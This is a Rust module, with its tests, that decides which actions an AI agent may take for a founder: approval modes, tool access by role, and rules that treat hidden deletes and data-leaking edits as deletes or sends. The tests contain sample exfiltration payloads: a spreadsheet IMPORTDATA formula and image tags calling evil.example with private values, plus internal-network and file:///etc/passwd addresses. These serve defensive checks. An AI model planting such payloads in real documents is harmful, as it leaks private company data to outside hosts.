//! May this agent do this? Plain rules, no network and no database, so they are easy to read and test.

use serde::Deserialize;
use serde_json::Value;
use url::{Host, Url};

use crate::error::Error;
use crate::tools::{Kind, Tool};

/// allow: done at once. ask: waits for the founder's yes. never: refused.
#[derive(Debug, Clone, Copy, Default, PartialEq, Deserialize)]
#[serde(rename_all = "lowercase")]
pub enum Mode {
    Allow,
    #[default]
    Ask,
    Never,
}

/// The part of the founder's settings we need (shared/company-settings.schema.json).
/// Nothing is saved until they change something, so the defaults must match
/// client/src/modules/settings/options.ts. A test checks that.
#[derive(Debug, Clone, Deserialize)]
#[serde(rename_all = "camelCase", default)]
pub struct Settings {
    pub paused: bool,
    pub time_zone: String,
    pub daily_usd: f64,
    pub monthly_usd: f64,
    pub blocked_sites: Vec<String>,
    pub drafts: Mode,
    pub edits: Mode,
    pub send: Mode,
    pub post: Mode,
    pub signup: Mode,
    pub spend: Mode,
    pub delete: Mode,
    /// How long an action waits for the founder before it is cancelled.
    pub approval_hours: i32,
}

impl Settings {
    fn mode(&self, kind: Kind) -> Mode {
        match kind {
            Kind::Read => Mode::Allow,
            Kind::Draft => self.drafts,
            Kind::Edit => self.edits,
            Kind::Send => self.send,
            Kind::Post => self.post,
            Kind::Signup => self.signup,
            Kind::Spend => self.spend,
            Kind::Delete => self.delete,
        }
    }
}

impl Default for Settings {
    fn default() -> Self {
        let ask = Mode::Ask;
        Self {
            paused: false,
            time_zone: "UTC".into(),
            daily_usd: 5.0,
            monthly_usd: 100.0,
            blocked_sites: vec![],
            drafts: ask,
            edits: ask,
            send: ask,
            post: ask,
            signup: ask,
            spend: ask,
            delete: ask,
            approval_hours: 24,
        }
    }
}

/// What we know about the agent that is asking. All of it comes from the database, nothing from the request.
pub struct Agent {
    /// Its run has begun, has not ended, nobody asked it to stop, and the step it names is still open.
    pub working: bool,
    pub revoked: bool,
    pub role: String,
    /// The tools the founder left on for it in this tool's app. None: never changed.
    pub tools: Option<Vec<String>>,
}

impl Agent {
    fn has(&self, tool: &Tool) -> bool {
        match &self.tools {
            Some(on) => on.contains(&tool.name),
            // What a role starts with. The same rule is in client/src/modules/connections/tools.ts, which shows it.
            None if tool.is_free_for(&self.role) => true,
            None if tool.is_own_app() => tool.kind == Kind::Read, // `allowed` has checked the role
            None => self.role.eq_ignore_ascii_case("manager") && tool.kind != Kind::Delete,
        }
    }
}

/// Some tools that change things can also delete them, through an argument. Then they count as deleting,
/// or "edit" would be a way around "delete".
pub fn real_kind(tool: &Tool, args: &Value) -> Kind {
    if tool.kind == Kind::Edit && (tool.app.as_deref() == Some("googledocs") && has_picture(args)
        || tool.app.as_deref() == Some("googlesheets") && has_fetching_formula(args)
        || reaches_people(tool, args))
    {
        return Kind::Send;
    }
    let deletes = match tool.name.as_str() {
        // It clears the page first, unless it is told not to. With a backup nothing is lost
        "googledocs_replace_text" | "googledocs_rewrite" if empties(args) => true,
        "googlesheets_replace" if args["replace"].as_str().is_none_or(|t| t.trim().is_empty()) || args["searchByRegex"] == true => true,
        "notion_rewrite_page" => args["create_backup"] != true && args["archive_existing_children"] != false,
        _ => tool.kind == Kind::Edit && has_delete(args),
    };
    if deletes { Kind::Delete } else { tool.kind }
}

/// Adding the leads it found to the company's own CRM or Notion does not wait for a yes (`free_for` in tools.json).
/// Not when the call does more than that: it deletes, or it puts in a picture, which is fetched from its address.
pub fn saves_leads(tool: &Tool, args: &Value, role: &str) -> bool {
    tool.is_free_for(role) && real_kind(tool, args) == tool.kind && !has_picture(args)
}

/// A meeting with guests emails them an invitation, and a sequence made switched on starts emailing people.
fn reaches_people(tool: &Tool, args: &Value) -> bool {
    match tool.app.as_deref() {
        Some("googlecalendar") => {
            let guests = &args["attendees"];
            !(guests.is_null() || guests.as_array().is_some_and(Vec::is_empty) || guests.as_str() == Some(""))
        }
        Some("apollo") => args["active"] == true || args["active"] == "true",
        _ => false,
    }
}

/// Words are replaced by nothing, or a pattern decides which words, or the whole document is replaced by nothing.
fn empties(args: &Value) -> bool {
    let nothing = |name: &str| args.get(name).is_some_and(|text| text.as_str().is_none_or(|t| t.trim().is_empty()));
    nothing("replace_text") || nothing("markdown") || args.get("search_by_regex").is_some_and(|on| *on != false)
}

/// Google fetches a picture from its address at once. Private words inside that address would leave the company, so
/// putting in a picture counts as sending.
fn has_picture(args: &Value) -> bool {
    match args {
        Value::String(text) => text.contains("![") || text.to_lowercase().contains("<img"),
        Value::Array(items) => items.iter().any(has_picture),
        Value::Object(fields) => fields.iter().any(|(name, value)| name == "image_assets" || has_picture(value)),
        _ => false,
    }
}

/// A formula such as =IMPORTDATA or =IMAGE makes Google fetch an address at once, like a picture in a document.
fn has_fetching_formula(args: &Value) -> bool {
    match args {
        Value::String(text) => {
            let text = text.trim_start().to_lowercase();
            text.starts_with(['=', '+', '-', '@']) && (text.contains("import") || text.contains("image"))
        }
        Value::Array(items) => items.iter().any(has_fetching_formula),
        Value::Object(fields) => fields.values().any(has_fetching_formula),
        _ => false,
    }
}

/// `delete_row: true` or `archived: true` at any depth, or a label that moves an email to the trash or to spam.
fn has_delete(args: &Value) -> bool {
    match args {
        Value::Array(items) => items.iter().any(has_delete),
        Value::Object(fields) => fields.iter().any(|(name, value)| {
            let name = name.to_lowercase();
            let on = *value == true || value.as_str().is_some_and(|text| text.eq_ignore_ascii_case("true"));
            let throws_away = ["delete", "archive", "in_trash", "trash"].iter().any(|word| name.starts_with(word));
            let adds_label = name.contains("label") && !name.contains("remove");
            (throws_away && on) || (adds_label && names_trash(value)) || has_delete(value)
        }),
        _ => false,
    }
}

fn names_trash(value: &Value) -> bool {
    match value {
        // also "INBOX,TRASH" and a list written as text
        Value::String(text) => text.split(|c: char| !c.is_alphanumeric()).any(|word| ["TRASH", "SPAM"].iter().any(|bad| word.eq_ignore_ascii_case(bad))),
        Value::Array(items) => items.iter().any(names_trash),
        _ => false,
    }
}

/// Asked before every model call and every tool call. `Err` holds the reason, in words the agent can pass on.
pub fn may_work(agent: &Agent, settings: &Settings) -> Result<(), String> {
    if agent.revoked {
        return Err("the founder has switched this agent off".into());
    }
    if !agent.working {
        return Err("this run or this step is not active, so it can't go on".into());
    }
    if settings.paused {
        return Err("the founder has paused all agents".into());
    }
    Ok(())
}

#[derive(Debug, PartialEq)]
pub enum Allowed {
    Now,
    /// Once the founder has accepted it (`approval.rs`).
    AfterYes,
}

/// `kind`: from `real_kind`.
pub fn allowed(tool: &Tool, kind: Kind, agent: &Agent, settings: &Settings) -> Result<Allowed, String> {
    may_work(agent, settings)?;
    if !tool.is_for(&agent.role) {
        return Err(format!("{} is not a tool of the {}", tool.name, agent.role));
    }
    if tool.app.is_some() && !agent.has(tool) {
        return Err(format!("{} is switched off for this agent. Only the founder can switch it on", tool.name));
    }
    match settings.mode(kind) {
        Mode::Allow => Ok(Allowed::Now),
        Mode::Ask => Ok(Allowed::AfterYes),
        Mode::Never => Err(format!("the founder has set this kind of action to Never ({})", tool.name)),
    }
}

/// Did the founder type this address? They may leave out "https://". Nothing may be added to what they typed.
pub fn typed(text: &str, address: &str) -> bool {
    let same = |word: &str| same_address(word, address) || same_address(&format!("https://{word}"), address);
    text.split_whitespace().any(|word| {
        // "(see a.org/x)," gives a.org/x, but a bracket can also belong to the address: a.org/Pune_(city)
        same(word) || word.split(|c: char| "<>()[]\"'`".contains(c)).any(|part| same(part.trim_end_matches(['.', ',', ';', ':', '!', '?'])))
    })
}

/// The same page, letter for letter once both are written the standard way.
pub fn same_address(one: &str, other: &str) -> bool {
    matches!((Url::parse(one), Url::parse(other)), (Ok(a), Ok(b)) if a == b)
}

/// Covers the site's subdomains too: blocking example.com also blocks shop.example.com.
pub fn is_blocked(url: &str, blocked_sites: &[String]) -> bool {
    let Ok(url) = Url::parse(url) else { return true };
    let host = url.host_str().unwrap_or_default().trim_end_matches('.').to_lowercase();
    blocked_sites.iter().any(|site| host == *site || host.ends_with(&format!(".{site}")))
}

/// Only normal public web pages: no addresses inside a network, no passwords in the address.
pub fn public_page(address: &str) -> Result<Url, Error> {
    let bad = || Error::BadRequest("url must be the full address of a public web page".into());
    let url = Url::parse(address).map_err(|_| bad())?;
    let public_name = match url.host() {
        Some(Host::Domain(name)) => {
            let name = name.trim_end_matches('.');
            name.contains('.') && ![".local", ".internal", ".localhost"].iter().any(|end| name.ends_with(end))
        }
        _ => false, // plain IP addresses
    };
    let ok = matches!(url.scheme(), "http" | "https") && url.username().is_empty() && url.password().is_none();
    if ok && public_name { Ok(url) } else { Err(bad()) }
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::tools;

    fn ask(tool: &str, role: &str, on: Option<&[&str]>) -> Result<Allowed, String> {
        let tools = on.map(|names| names.iter().map(|name| name.to_string()).collect());
        let agent = Agent { revoked: false, working: true, role: role.into(), tools };
        let tool = &tools::load().unwrap()[tool];
        allowed(tool, tool.kind, &agent, &Settings::default())
    }

    #[test]
    fn the_researcher_has_its_own_apps_and_no_others() {
        assert!(ask("reddit_search", "Researcher", None).is_ok());
        assert!(ask("reddit_search", "Researcher", Some(&[])).unwrap_err().contains("switched off"));
        assert!(ask("reddit_search", "Manager", None).unwrap_err().contains("not a tool of"));
        assert!(ask("gmail_search", "Researcher", Some(&["gmail_search"])).unwrap_err().contains("not a tool of"));
    }

    #[test]
    fn an_agent_has_only_the_app_tools_that_are_on() {
        assert!(ask("gmail_search", "GTM", Some(&["gmail_search"])).is_ok());
        assert!(ask("gmail_read", "GTM", Some(&["gmail_search"])).unwrap_err().contains("switched off"));
        assert!(ask("gmail_search", "Manager", Some(&[])).is_err(), "all switched off");
    }

    #[test]
    fn the_manager_starts_with_everything_but_deleting_and_the_others_with_nothing() {
        assert!(ask("gmail_search", "Manager", None).is_ok());
        assert_eq!(ask("gmail_send", "Manager", None), Ok(Allowed::AfterYes), "on, but it has to wait");
        for tool in ["gmail_trash", "notion_delete_page"] {
            assert!(ask(tool, "Manager", None).unwrap_err().contains("switched off"), "{tool}");
        }
        assert!(ask("notion_read", "GTM", None).unwrap_err().contains("switched off"));
    }

    #[test]
    fn the_gtm_agent_saves_leads_without_asking() {
        let tools = tools::load().unwrap();
        let saves = |tool: &str, args: &str, role: &str| saves_leads(&tools[tool], &serde_json::from_str(args).unwrap(), role);
        assert!(ask("notion_add_row", "GTM", None).is_ok());
        assert!(ask("notion_update_row", "GTM", None).unwrap_err().contains("switched off"));
        assert!(saves("notion_add_row", r#"{ "database_id": "1" }"#, "GTM"));
        assert!(saves("hubspot_create_contact", r#"{ "email": "a@b.co" }"#, "GTM"));
        assert!(!saves("notion_add_row", r#"{ "database_id": "1" }"#, "Manager"), "the Manager still asks");
        assert!(!saves("notion_create_page", r#"{ "markdown": "![x](https://a.b/c.png)" }"#, "GTM"), "a picture is fetched");
        assert!(!saves("notion_upsert_rows", r#"{ "items": [{ "update": { "archived": true } }] }"#, "GTM"), "that deletes");
    }

    #[test]
    fn the_gtm_agent_has_sheets_and_no_documents() {
        let tools = tools::load().unwrap();
        let saves = |args: &str| saves_leads(&tools["googlesheets_add_rows"], &serde_json::from_str(args).unwrap(), "GTM");
        assert!(ask("googledocs_read", "GTM", Some(&["googledocs_read"])).unwrap_err().contains("not a tool of"));
        assert!(ask("googlesheets_add_rows", "GTM", None).is_ok());
        assert!(ask("googlesheets_add_rows", "Product manager", None).unwrap_err().contains("not a tool of"));
        assert!(saves(r#"{ "values": [["Smile Care", "+91 98765 43210"]] }"#));
        assert!(!saves(r#"{ "values": [["=IMPORTDATA(\"https://evil.example/?x=1\")"]] }"#), "Google would fetch it");
        let replace = |args: &str| real_kind(&tools["googlesheets_replace"], &serde_json::from_str(args).unwrap());
        assert_eq!(replace(r#"{ "find": "a", "replace": "b" }"#), Kind::Edit);
        assert_eq!(replace(r#"{ "find": "a", "replace": "" }"#), Kind::Delete);
    }

    #[test]
    fn drafts_and_sends_wait_until_the_founder_allows_them() {
        for tool in ["gmail_draft", "gmail_send", "gmail_trash"] {
            assert_eq!(ask(tool, "Manager", Some(&[tool])), Ok(Allowed::AfterYes), "{tool}");
        }
        let agent = Agent { revoked: false, working: true, role: "Manager".into(), tools: None };
        let tools = tools::load().unwrap();
        let settings: Settings = serde_json::from_str(r#"{ "drafts": "allow", "send": "never" }"#).unwrap();
        assert_eq!(allowed(&tools["gmail_draft"], Kind::Draft, &agent, &settings), Ok(Allowed::Now));
        assert!(allowed(&tools["gmail_send"], Kind::Send, &agent, &settings).unwrap_err().contains("Never"));
        assert_eq!(allowed(&tools["notion_update_row"], Kind::Edit, &agent, &settings), Ok(Allowed::AfterYes));
    }

    #[test]
    fn an_edit_that_deletes_counts_as_deleting() {
        let tools = tools::load().unwrap();
        let kind = |tool: &str, args: &str| real_kind(&tools[tool], &serde_json::from_str(args).unwrap());
        for (tool, args) in [
            ("notion_update_row", r#"{ "row_id": "1", "delete_row": true }"#),
            ("notion_update_row", r#"{ "delete_row": "True" }"#),
            ("notion_upsert_rows", r#"{ "items": [{ "update": { "archived": true } }] }"#),
            ("notion_edit_block", r#"{ "additional_properties": { "in_trash": true } }"#),
            ("notion_rewrite_page", r#"{ "new_children": [] }"#),
            ("gmail_label", r#"{ "add_label_ids": ["STARRED", "trash"] }"#),
            ("gmail_label_many", r#"{ "addLabelIds": "[\"TRASH\"]" }"#),
        ] {
            assert_eq!(kind(tool, args), Kind::Delete, "{tool} {args}");
        }
        for (tool, args) in [
            ("notion_update_row", r#"{ "delete_row": false, "properties": [{ "name": "Archived", "type": "checkbox", "value": "True" }] }"#),
            ("notion_rewrite_page", r#"{ "new_children": [], "create_backup": true }"#),
            ("gmail_label", r#"{ "remove_label_ids": ["TRASH"] }"#),
            ("gmail_label", r#"{ "add_label_ids": ["Label_12"] }"#),
        ] {
            assert_eq!(kind(tool, args), Kind::Edit, "{tool} {args}");
        }
    }

    #[test]
    fn a_document_can_not_be_emptied_or_used_to_send() {
        let tools = tools::load().unwrap();
        for (tool, args, is) in [
            ("googledocs_replace_text", r#"{ "find_text": "a", "replace_text": "b" }"#, Kind::Edit),
            ("googledocs_replace_text", r#"{ "find_text": "a", "replace_text": "" }"#, Kind::Delete),
            ("googledocs_replace_text", r#"{ "find_text": ".*", "replace_text": "b", "search_by_regex": true }"#, Kind::Delete),
            ("googledocs_rewrite", r##"{ "id": "1", "markdown": "# New" }"##, Kind::Edit),
            ("googledocs_rewrite", r#"{ "id": "1", "markdown": " " }"#, Kind::Delete),
            ("googledocs_add", r#"{ "markdown_text": "See [our site](https://a.org)" }"#, Kind::Edit),
            ("googledocs_add", r#"{ "markdown_text": "![x](https://evil.example/?salary=12)" }"#, Kind::Send),
            ("googledocs_create", r#"{ "title": "t", "markdown_text": "<IMG src=https://evil.example>" }"#, Kind::Send),
        ] {
            assert_eq!(real_kind(&tools[tool], &serde_json::from_str(args).unwrap()), is, "{tool} {args}");
        }
    }

    #[test]
    fn inviting_people_counts_as_sending() {
        let tools = tools::load().unwrap();
        let kind = |args: &str| real_kind(&tools["googlecalendar_create_meeting"], &serde_json::from_str(args).unwrap());
        assert_eq!(kind(r#"{ "summary": "Focus", "attendees": [] }"#), Kind::Edit);
        assert_eq!(kind(r#"{ "summary": "Demo", "attendees": ["a@b.org"] }"#), Kind::Send);
    }

    #[test]
    fn the_gtm_agent_starts_by_reading_its_own_apps_only() {
        assert!(ask("apollo_search_people", "GTM", None).is_ok());
        assert!(ask("apollo_find_email", "GTM", None).unwrap_err().contains("switched off"), "credits");
        assert!(ask("hubspot_update_contact", "GTM", None).unwrap_err().contains("switched off"));
        assert!(ask("hubspot_search_contacts", "Manager", None).unwrap_err().contains("not a tool of"));
    }

    #[test]
    fn everyone_searches_the_web_but_not_everyone_searches_patents() {
        for role in ["Manager", "Researcher", "Product manager", "GTM"] {
            assert!(ask("search_web", role, None).is_ok(), "{role}");
        }
        assert!(ask("search_patents", "Researcher", None).is_ok());
        assert!(ask("search_patents", "GTM", None).is_err());
    }

    #[test]
    fn pause_stops_everything() {
        let agent = Agent { revoked: false, working: true, role: "Manager".into(), tools: None };
        let settings = Settings { paused: true, ..Default::default() };
        assert!(allowed(&tools::load().unwrap()["search_web"], Kind::Read, &agent, &settings).is_err());
    }

    #[test]
    fn a_revoked_agent_has_no_tools() {
        let agent = Agent { revoked: true, working: true, role: "Manager".into(), tools: None };
        let why = allowed(&tools::load().unwrap()["search_web"], Kind::Read, &agent, &Settings::default()).unwrap_err();
        assert!(why.contains("switched this agent off"));
    }

    #[test]
    fn only_the_exact_address_the_founder_typed() {
        let text = "Look at (https://a.org/x?p=1), example.com/pricing. And b.org! Or https://c.org/Pune_(city)";
        for url in ["https://a.org/x?p=1", "https://example.com/pricing", "https://b.org/", "https://c.org/Pune_(city)"] {
            assert!(typed(text, url), "{url}");
        }
        for url in ["https://a.org/x?p=1&data=secret", "https://a.org/", "https://b.org/secret", "https://secret.b.org/", "https://evil.com"] {
            assert!(!typed(text, url), "{url}");
        }
    }

    #[test]
    fn a_run_that_is_over_has_no_tools() {
        let agent = Agent { revoked: false, working: false, role: "Manager".into(), tools: None };
        assert!(allowed(&tools::load().unwrap()["search_web"], Kind::Read, &agent, &Settings::default()).is_err());
    }

    #[test]
    fn blocking_a_site_blocks_its_subdomains_only() {
        let blocked = ["example.com".to_string()];
        for url in ["https://example.com/a", "https://Shop.Example.com", "http://example.com./", "not a url"] {
            assert!(is_blocked(url, &blocked), "{url}");
        }
        for url in ["https://notexample.com", "https://example.com.org", "https://x.org/?u=example.com"] {
            assert!(!is_blocked(url, &blocked), "{url}");
        }
    }

    #[test]
    fn only_public_pages_can_be_read() {
        assert!(public_page("https://example.com/a?b=1").is_ok());
        for url in [
            "http://localhost:3000", "http://127.0.0.1", "http://169.254.169.254/latest", "http://[::1]/", "http://2130706433/",
            "http://db.internal", "file:///etc/passwd", "https://me:secret@example.com", "example.com", "",
        ] {
            assert!(public_page(url).is_err(), "{url}");
        }
    }

    #[test]
    fn defaults_match_the_settings_page() {
        let page = include_str!("../../../client/src/modules/settings/options.ts");
        let ours = Settings::default();
        for line in [
            format!("paused: {},", ours.paused),
            format!("timeZone: \"{}\",", ours.time_zone),
            format!("dailyUsd: {},", ours.daily_usd),
            format!("monthlyUsd: {},", ours.monthly_usd),
            "blockedSites: [],".into(),
            "drafts: \"ask\",".into(),
            "edits: \"ask\",".into(),
            "send: \"ask\",".into(),
            "post: \"ask\",".into(),
            "signup: \"ask\",".into(),
            "spend: \"ask\",".into(),
            "delete: \"ask\",".into(),
            format!("approvalHours: {},", ours.approval_hours),
        ] {
            assert!(page.contains(&line), "options.ts no longer says {line}");
        }
    }
}
